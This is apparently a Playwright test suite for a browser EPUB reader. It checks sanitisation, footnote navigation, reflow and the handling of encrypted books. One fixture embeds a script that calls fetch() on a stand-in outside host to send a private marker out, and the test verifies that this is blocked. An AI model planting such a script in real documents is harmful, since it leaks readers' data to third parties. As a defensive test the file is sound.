import { expect, test, type Page } from '@playwright/test';
import { book, png } from '../../apps/web/tests/epub-fixture.mjs';

async function open(page: Page, file: File) {
  await page.locator('input[type=file]').setInputFiles({
    name: file.name, mimeType: 'application/epub+zip', buffer: Buffer.from(await file.arrayBuffer()),
  });
}

test('a local EPUB keeps active content inert, displays an embedded image and follows a footnote both ways', async ({ page, context }) => {
  await page.setViewportSize({ width: 390, height: 844 });
  await page.goto('/reader');
  const origin = new URL(page.url()).origin;
  const leaks: string[] = [];
  await context.route('**/*', route => {
    const request = route.request();
    const url = new URL(request.url());
    if ((url.protocol.startsWith('http') && url.origin !== origin)
      || [url.href, JSON.stringify(request.headers()), request.postData() ?? ''].some(value => /Private-8237/.test(value))) {
      leaks.push(request.method());
      return route.abort();
    }
    return route.continue();
  });
  const storage = () => page.evaluate(() => JSON.stringify([localStorage, sessionStorage]));
  const before = await storage();
  const article = page.getByRole('article');
  await open(page, book({
    body: `<p id="back">Private-8237 <a href="../two.xhtml#note">[1]</a></p>
      <script>fetch("https://example.invalid/Private-8237")</script>
      <p><a href="https://example.invalid">普通文本</a></p>
      <img src="https://example.invalid/image" alt="远程图"/>
      <img src="../dot.png" alt="圆点"/>`,
    extra: [['OPS/dot.png', png]],
  }));
  await expect(article).toContainText('前篇');
  await expect(article).toContainText('Private-8237');
  await expect(article).toContainText('普通文本');
  await expect(article).toContainText('远程图');
  await expect(article.locator('script,iframe,a[href]')).toHaveCount(0);
  await expect(article.locator('img')).toHaveCount(1);
  const picture = article.getByRole('img', { name: '圆点' });
  await expect.poll(() => picture.evaluate((img: HTMLImageElement) => img.naturalWidth)).toBe(1);
  await article.getByRole('button', { name: '[1]', exact: true }).click();
  await expect(article).toContainText('注释');
  await article.getByRole('button', { name: '返回', exact: true }).click();
  await expect(article).toContainText('Private-8237');
  expect(await storage()).toBe(before);
  expect(leaks).toEqual([]);
});

test('encrypted EPUBs fail locally and the next valid EPUB 2 selection recovers', async ({ page }) => {
  await page.goto('/reader');
  await open(page, book({ extra: [['META-INF/encryption.xml', '<encryption/>']] }));
  const alert = page.getByRole('main').getByRole('alert');
  await expect(alert).toContainText('加密');
  await expect(alert).not.toContainText('Private-8237');
  await expect(page.getByRole('article')).toHaveCount(0);
  await open(page, book({ v2: true }));
  await expect(page.getByRole('article')).toContainText('目录甲');
  await expect(alert).toHaveCount(0);
});

test('a footnote in the second fragment returns to its part of the source after reflow', async ({page}) => {
  await page.setViewportSize({width:1280,height:850});
  await page.goto('/reader');
  await open(page,book({body:'<p>'+'甲'.repeat(1500)+'<span id="back">乙</span><a href="../two.xhtml#note">[1]</a></p>'}));
  const article = page.getByRole('article');
  await expect(article).toContainText('甲');
  const note = article.getByRole('button',{name:'[1]',exact:true});
  await expect(note).toHaveCount(0);
  await page.getByRole('button',{name:'下一页'}).click();
  await note.click();
  await expect(article).toContainText('注释');
  await page.setViewportSize({width:390,height:844});
  await article.getByRole('button',{name:'返回',exact:true}).click();
  await expect(article.locator('mark')).toHaveText('乙');
  await expect(note).toBeVisible();
});
